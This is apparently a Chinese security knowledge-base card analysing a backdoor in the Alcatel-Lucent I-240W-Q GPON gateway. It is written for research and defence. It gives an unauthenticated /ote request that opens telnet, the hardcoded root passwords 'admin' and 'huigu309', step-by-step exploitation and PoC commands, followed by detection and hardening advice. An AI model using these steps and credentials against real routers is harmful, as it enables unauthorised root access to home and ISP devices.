---
id: iot-alcatel-lucent-i240wq-gpon-ote-http-telnet-backdoor-hardcoded-cred
title: Alcatel-Lucent I-240W-Q GPON 网关：未授权 GET /ote 关闭 telnet 防火墙，配合 telnetd/Dropbear 硬编码 root 凭据（admin、huigu309）登录 shell
type: scenario
domain: iot
path: iot
technique: gpon-i240wq-ote-http-telnet-firewall-hardcoded-root-cred
tags:
- iot
- gpon
- router
- telnet
- backdoor
- hardcoded-credential
- unauth
- arm
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
affected_versions: Alcatel-Lucent I-240W-Q
verification:
  verified_by: V1355
  verified_at: '2026-12-17T09:39:25+08:00'
  notes: '已对照原文全文与 14 张图片核对：webLoginCheck 对 ote/otd 的 strstr 匹配、curl /ote 后 23/tcp open、/otd 重开过滤、telnetd 硬编码 root/admin 与 root/huigu309（Dropbear 同）、ONT>enable→system/shell/ 均与原文及截图一致（修正 aOtd 分支寄存器为 MOVNE R2, #2）；cve 为空（原文未给该后门 CVE）；affected_versions=Alcatel-Lucent I-240W-Q 为原文明确的分析设备型号；dedup 复跑仅与本篇溢出卡 related，非同链；无 CTF/来源/URL 字段。未验证点：未在本机复现，未实测 Dropbear 凭据。'
url: /docs/iot/iot-alcatel-lucent-i240wq-gpon-ote-http-telnet-backdoor-hardcoded-cred/
draft: false
kb_aliases:
- GPON /ote 后门
- I-240W-Q telnet 后门
- webLoginCheck ote otd
- GPON 硬编码 root 密码
- huigu309
- GPON Home Gateway 开启 telnet
---

## 一句话结论

Alcatel-Lucent I-240W-Q GPON 家庭网关的 Web 管理程序 `/bin/WebMgr` 在 `webLoginCheck` 里对 URI 做 `strstr` 匹配 `"ote"` / `"otd"`：未授权请求 `GET http://192.168.1.1/ote` 即可关闭 telnet 端口 23 的防火墙过滤（`/otd` 重新启用）；端口打开后用 `/bin/telnetd` 中硬编码的 root 凭据 `root/admin`、`root/huigu309`（同样硬编码在 Dropbear SSH 中）登录，经 `ONT>enable` → `system/shell/` 即可拿到设备 shell。

## 原理

- **隐藏命令在 webLoginCheck 里**：设备 Web 管理控制台由 `/bin/WebMgr` 提供。`webLoginCheck` 函数除正常登录校验之外，对请求串做两段 `strstr`：`MOV R0, R4; LDR R1, =aOte; BL strstr; SUBS R5, R0, #0; BEQ loc_A55C`，以及同一块里的 `LDR R1, =aOtd; BL strstr`——即处理 `"ote"` 与 `"otd"` 两个命令，命中后走单独的开关逻辑（`aOtd` 分支带 `MOVNE R2, #2` 等）。"ote" 命令实际效果是关闭 telnet 23 端口的防火墙过滤，"otd" 重新启用过滤。
- **默认端口是 filter 的**：nmap `-sT -p23,22 192.168.1.1` 显示 23/tcp、22/tcp 均为 filtered（设备本来跑 telnet 与 SSH 服务供 ISP 远程管理，但被防火墙挡住）。
- **未授权开关**：`curl http://192.168.1.1/ote` 返回跳转到 `login.html` 的页面（未鉴权也生效），随后 `nmap -p23` 显示 `23/tcp open telnet`；发送 `curl http://192.168.1.1/otd` 则恢复防火墙过滤。等于一个远程开关 telnet 的后门。
- **硬编码凭据**：逆向 `/bin/telnetd` 的登录校验：`strcmp(user, "root")` 成功后再 `strcmp(pass, "admin")` 或 `strcmp(pass, "huigu309")` 任一命中就置登录成功标志（`loc_C408: str [r11,#-0x18], #1`）。实测 `root/admin` 与 `root/huigu309` 都能登录；同一组凭据也被硬编码进 Dropbear（SSH）服务。
- **登录即 shell**：telnet 登录后提示 `ONT>enable`，再 `#ONT>system/shell/` 得到 `#ONT/system/shell>` 完整 shell（`ls` 可见 bin、dev、etc、home、lib、linuxrc、mnt、opt、proc、root、sbin、sys、tmp、ulimage、usr、var、web）。
- **为什么成立**：多家供应商的 GPON 网关共用同源固件核心（仅被 ISP 轻度定制），厂商在 WebMgr 里遗留的运维/调试命令（ote/otd）没有做鉴权，与服务默认的防火墙策略组合后就成了一条「未授权开 telnet → 硬编码口令登录 → root shell」的链。

## 触发条件

- 目标为 Alcatel-Lucent I-240W-Q GPON 家庭网关（文中设备：ARM armv5tel，Feroceon 88FR131 rev 1 (v5l)）；同源 GPON 固件的其他供应商设备也可能具备同类端点；
- 能访问设备的 Web 管理界面（通常仅局域网侧；同类 GPON 设备在 Shodan/Zoomeye 也有公网暴露）；
- 无需预先开放 22/23 端口——`/ote` 会把 23 端口的防火墙过滤关掉。

## 利用步骤

1. 确认端口状态：`nmap -sT -p23,22 <ip>`，22/23 显示 filtered。
2. `curl http://<ip>/ote` 关闭 telnet 防火墙过滤；再 `nmap -p23 <ip>` 应显示 `23/tcp open telnet`。
3. `telnet <ip> 23`，用硬编码凭据 `root/admin` 或 `root/huigu309` 登录。
4. 输入 `enable` → `system/shell/` 进入完整 shell。
5. 收尾：`curl http://<ip>/otd` 重新启用防火墙过滤（或保持 telnet 以继续利用）。

## PoC

```text
# 1) 关闭 telnet 防火墙（未授权 GET）
curl http://192.168.1.1/ote
nmap -p23 192.168.1.1          # 23/tcp open telnet

# 2) 硬编码凭据登录
telnet 192.168.1.1 23
# Login as: root
# Password: admin        （或 huigu309）
ONT>enable
#ONT>system/shell/
#ONT/system/shell>ls

# 3) 重新启用防火墙过滤
curl http://192.168.1.1/otd
```

## 变体与关联

- 同设备另一条链（认证后 WebMgr usb_Form strcpy 栈溢出 → CVE-2019-3921）：[[iot-alcatel-lucent-i240wq-gpon-webmgr-usbform-strcpy-stack-overflow-heap-shellcode-cve-2019-3921]]。
- 背景（同族 GPON 网关历史链，不在本卡范围）：CVE-2018-10561（认证绕过）+ CVE-2018-10562（命令注入），被 Mettle、Muhstick、Mirai、Hajime、Satori 等僵尸网络武器化。
- 同类「路由器隐藏 HTTP 端点/后门开关 telnet」：[[iot-dlink-dwr932b-appmgr-helodbg-udp-39889-telnetd-root-backdoor]]、[[iot-tenda-ac15-goform-telnet-command-injection]]、[[iot-hg261gs-telnet-cgi-inputcmd-command-injection-root-telnet]]。
- 同类「telnetd/Dropbear 硬编码 root 凭据」：[[iot-hisilicon-dvr-telnet-hardcoded-root-des-hash-xc3511]]、[[iot-hisilicon-dvr-sofia-hardcoded-password-i0to5wv9]]。
- 变体思路：在 Web 管理二进制里搜 `strstr`/`strcmp` 引用的短字符串（调试命令、`ote`/`otd` 之类缩写），对照路由器默认防火墙策略（iptables 过滤 23/22），常能发现未鉴权的开关接口；用 `strings`/反编译 telnetd、dropbear、httpd 找 `strcmp` 口令比较分支，常见硬编码凭据。

## 检测与防御

- 检测：Web 访问日志出现 `/ote`、`/otd` 等非页面路径；23/tcp 或 22/tcp 端口状态由 filtered 变 open；telnet root 登录事件。
- 防御：升级到厂商（Nokia）发布的修复固件；WAN 侧不暴露 Web 管理界面；在网关/边界封禁管理界面的 /ote /otd 路径；限制 23/22 端口访问。
- 加固：固件层移除未鉴权的调试命令、不再使用硬编码口令；ISP 侧推动设备自动升级。
